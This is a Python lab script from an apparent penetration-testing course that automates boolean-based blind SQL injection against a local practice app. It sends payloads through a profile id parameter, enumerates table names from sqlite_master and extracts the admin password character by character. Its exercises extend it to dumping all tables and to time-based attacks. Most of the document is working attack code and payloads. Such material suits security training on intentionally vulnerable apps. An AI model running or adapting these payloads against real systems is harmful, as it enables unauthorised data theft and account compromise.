#!/usr/bin/env python3
"""
============================================================================
MODULE 4, LAB 13: Blind SQL Injection — Extracting Data Without Seeing It
============================================================================

🎯 OBJECTIVE: Learn blind SQL injection — the technique used when the
              application doesn't show query results or error messages.

💡 WHY THIS MATTERS:
   - Many apps don't display SQL errors (good security practice!)
   - But they're STILL vulnerable to SQL injection
   - Blind SQLi is slower but just as devastating
   - Understanding this separates beginners from skilled pentesters

📝 HOW TO RUN:
   1. Start the vulnerable app first
   2. python3 13_blind_sqli.py

============================================================================
"""

import requests
import string
import sys
import time

BASE_URL = "http://127.0.0.1:5000"
session = requests.Session()


def main():
    print("""
╔══════════════════════════════════════════════════════╗
║       👁️  Blind SQL Injection Lab                    ║
║       Extracting data one bit at a time              ║
╚══════════════════════════════════════════════════════╝
    """)
    
    # Check connectivity
    try:
        requests.get(f"{BASE_URL}/login", timeout=3)
    except requests.ConnectionError:
        print("[-] Cannot reach the vulnerable app! Start it first.")
        sys.exit(1)
    
    # Log in first
    session.post(f"{BASE_URL}/login", data={"username": "john", "password": "password123"})
    print("[+] Logged in as john\n")
    
    # Run the blind SQLi demonstrations
    demo_boolean_blind()
    demo_extract_table_names()
    demo_extract_password()
    
    print("\n" + "=" * 60)
    print("  ✅ Blind SQL Injection Lab Complete!")
    print("=" * 60)


# ============================================================================
# BOOLEAN-BASED BLIND SQL INJECTION
# ============================================================================

def demo_boolean_blind():
    """
    Demonstrate boolean-based blind SQL injection.
    
    🔍 HOW IT WORKS:
    
    In blind SQLi, we can't SEE the query results. Instead, we ask
    the database YES/NO questions and observe the page's response.
    
    We use the PROFILE page's id parameter:
        /profile?id=2               → Shows john's profile (TRUE)
        /profile?id=2 AND 1=1       → Shows john's profile (TRUE — 1=1 is true)
        /profile?id=2 AND 1=2       → Shows nothing (FALSE — 1=2 is false)
    
    If the page content changes between TRUE and FALSE conditions,
    we can ask ANY yes/no question about the database!
    
    Example: "Is the first character of the admin password 'a'?"
        /profile?id=2 AND (SELECT SUBSTR(password,1,1) FROM users WHERE username='admin') = 'a'
        → If profile shows → YES, first char is 'a'
        → If profile is empty → NO, first char is NOT 'a'
    """
    
    print("=" * 60)
    print("  DEMO 1: Boolean-Based Blind SQLi Concept")
    print("=" * 60)
    
    # First, establish our baseline responses
    print("\n[*] Establishing TRUE and FALSE baselines...")
    
    # TRUE condition — page should show the user profile
    true_response = session.get(f"{BASE_URL}/profile", params={"id": "2 AND 1=1"})
    true_length = len(true_response.text)
    
    # FALSE condition — page should show "User not found" or be empty
    false_response = session.get(f"{BASE_URL}/profile", params={"id": "2 AND 1=2"})
    false_length = len(false_response.text)
    
    print(f"    TRUE response length:  {true_length} bytes")
    print(f"    FALSE response length: {false_length} bytes")
    
    if true_length != false_length:
        print(f"    [+] ✅ Responses differ! Blind SQLi is possible!")
        print(f"        Difference: {abs(true_length - false_length)} bytes")
    else:
        print(f"    [-] Responses are the same length. Trying content comparison...")
    
    # Store the threshold for later use
    global TRUE_LENGTH, FALSE_LENGTH
    TRUE_LENGTH = true_length
    FALSE_LENGTH = false_length
    
    # Demonstrate a simple yes/no question
    print("\n[*] Asking the database: 'Does a user called admin exist?'")
    
    payload = "2 AND (SELECT COUNT(*) FROM users WHERE username='admin') > 0"
    response = session.get(f"{BASE_URL}/profile", params={"id": payload})
    
    if len(response.text) > (TRUE_LENGTH + FALSE_LENGTH) / 2:
        print("    [+] Answer: YES — admin user exists!")
    else:
        print("    [-] Answer: NO — admin user doesn't exist")
    
    print()


def is_true(payload):
    """
    Helper function: Send a blind SQLi payload and determine if it's TRUE.
    
    Returns True if the condition evaluates to TRUE in the database.
    Returns False otherwise.
    
    🔍 PENTEST NOTE: This function is the CORE of blind SQLi.
       Every question we ask the database goes through this function.
    """
    response = session.get(f"{BASE_URL}/profile", params={"id": payload})
    
    # If the response length is closer to the TRUE baseline,
    # the condition was TRUE
    return len(response.text) > (TRUE_LENGTH + FALSE_LENGTH) / 2


# ============================================================================
# EXTRACTING TABLE NAMES (Blind)
# ============================================================================

def demo_extract_table_names():
    """
    Extract table names from the database using blind SQLi.
    
    🔍 HOW IT WORKS:
    We query sqlite_master (SQLite's metadata table) character by character.
    
    For each position, we try each possible character and check if it matches.
    
    Question: "Is the 1st character of the 1st table name 'a'?"
    Payload: 2 AND (SELECT SUBSTR(name,1,1) FROM sqlite_master WHERE type='table' LIMIT 1) = 'a'
    """
    
    print("=" * 60)
    print("  DEMO 2: Extracting Table Names (Blind)")
    print("=" * 60)
    
    print("\n[*] Extracting table names from sqlite_master...")
    print("    This goes character by character — watch the extraction!\n")
    
    # First, determine how many tables exist
    table_count = 0
    for i in range(1, 20):
        payload = f"2 AND (SELECT COUNT(*) FROM sqlite_master WHERE type='table') = {i}"
        if is_true(payload):
            table_count = i
            break
    
    print(f"    [+] Database has {table_count} tables")
    print()
    
    # Extract each table name
    # We use LIMIT and OFFSET to iterate through tables
    charset = string.ascii_lowercase + string.digits + "_"
    
    for table_idx in range(table_count):
        table_name = ""
        
        print(f"    [*] Extracting table #{table_idx + 1}: ", end="", flush=True)
        
        for char_pos in range(1, 30):  # Max table name length: 30
            found = False
            
            for char in charset:
                # Ask: "Is the Nth character of this table name equal to char?"
                payload = (
                    f"2 AND (SELECT SUBSTR(name,{char_pos},1) FROM sqlite_master "
                    f"WHERE type='table' LIMIT 1 OFFSET {table_idx}) = '{char}'"
                )
                
                if is_true(payload):
                    table_name += char
                    print(char, end="", flush=True)
                    found = True
                    break
            
            if not found:
                # No character matched — we've reached the end of the name
                break
        
        print(f"  ✅")
    
    print()


# ============================================================================
# EXTRACTING PASSWORDS (Blind)
# ============================================================================

def demo_extract_password():
    """
    Extract the admin password character by character using blind SQLi.
    
    🔍 HOW IT WORKS:
    For each character position in the password:
      1. Try each possible character (a-z, 0-9, special chars)
      2. Ask: "Is the Nth character of admin's password equal to X?"
      3. When we get TRUE, we've found that character
      4. Move to the next position
    
    This is SLOW but RELIABLE. Each character requires up to ~90 requests.
    
    🔍 OPTIMIZATION TECHNIQUES (used by sqlmap):
      - Binary search: Instead of trying a-z, ask "is it > 'm'?" to halve the search
      - Multi-threading: Test multiple positions simultaneously
      - Character frequency: Try common chars first (e, t, a, o, i, n, s, h, r)
    """
    
    print("=" * 60)
    print("  DEMO 3: Extracting Admin Password (Blind)")
    print("=" * 60)
    
    # Characters to try — ordered by frequency for speed
    charset = "etaoinsrhldcumfpgwybvkxjqz0123456789!@#$%_"
    
    # First, determine password length using binary search
    print("\n[*] Determining admin password length...")
    
    password_length = 0
    for length in range(1, 30):
        payload = (
            f"2 AND (SELECT LENGTH(password) FROM users "
            f"WHERE username='admin') = {length}"
        )
        if is_true(payload):
            password_length = length
            break
    
    print(f"    [+] Admin password length: {password_length} characters")
    
    # Now extract each character
    print(f"\n[*] Extracting admin password character by character...")
    print(f"    (Testing {len(charset)} characters per position)\n")
    
    password = ""
    total_requests = 0
    
    for pos in range(1, password_length + 1):
        found = False
        
        for char in charset:
            total_requests += 1
            
            # Ask: "Is the Nth character of admin's password equal to char?"
            payload = (
                f"2 AND (SELECT SUBSTR(password,{pos},1) FROM users "
                f"WHERE username='admin') = '{char}'"
            )
            
            if is_true(payload):
                password += char
                # Show progress with a nice visual
                display = password + "?" * (password_length - len(password))
                print(f"\r    Progress: [{display}] "
                      f"(position {pos}/{password_length}, "
                      f"{total_requests} requests)", end="", flush=True)
                found = True
                break
        
        if not found:
            password += "?"  # Unknown character
    
    print()
    print(f"\n    [+] ✅ ADMIN PASSWORD EXTRACTED: '{password}'")
    print(f"    [+] Total HTTP requests made: {total_requests}")
    print(f"    [+] Average requests per character: {total_requests / password_length:.1f}")
    
    # Demonstrate the binary search optimization
    print(f"\n    💡 Optimization Note:")
    print(f"       Brute force: ~{len(charset) // 2} requests per character (average)")
    print(f"       Binary search: ~{7} requests per character (log2 of charset)")
    print(f"       That's {(len(charset)//2) // 7}x faster!")
    print()


if __name__ == "__main__":
    main()


# ============================================================================
# 📝 EXERCISES FOR STUDENTS:
# ============================================================================
#
# 1. Implement binary search for character extraction:
#    Instead of trying each character, ask "is ASCII value > 77?"
#    If YES, search 78-126. If NO, search 32-77. Keep halving.
#    This reduces requests from ~45 to ~7 per character!
#
# 2. Extract ALL usernames and passwords, not just admin's.
#    Hint: Use LIMIT and OFFSET to iterate through users.
#
# 3. Add multi-threading: extract multiple characters simultaneously.
#    Hint: Use Python's concurrent.futures.ThreadPoolExecutor
#
# 4. Implement TIME-BASED blind SQLi:
#    Instead of checking page content, measure response time.
#    Use SQLite's RANDOMBLOB() to create delays for TRUE conditions.
#
# 5. CHALLENGE: Build a fully automated blind SQLi tool that:
#    - Auto-detects blind SQLi
#    - Extracts all table names
#    - Extracts all column names for each table
#    - Dumps all data from all tables
#    All without seeing any database output!
# ============================================================================
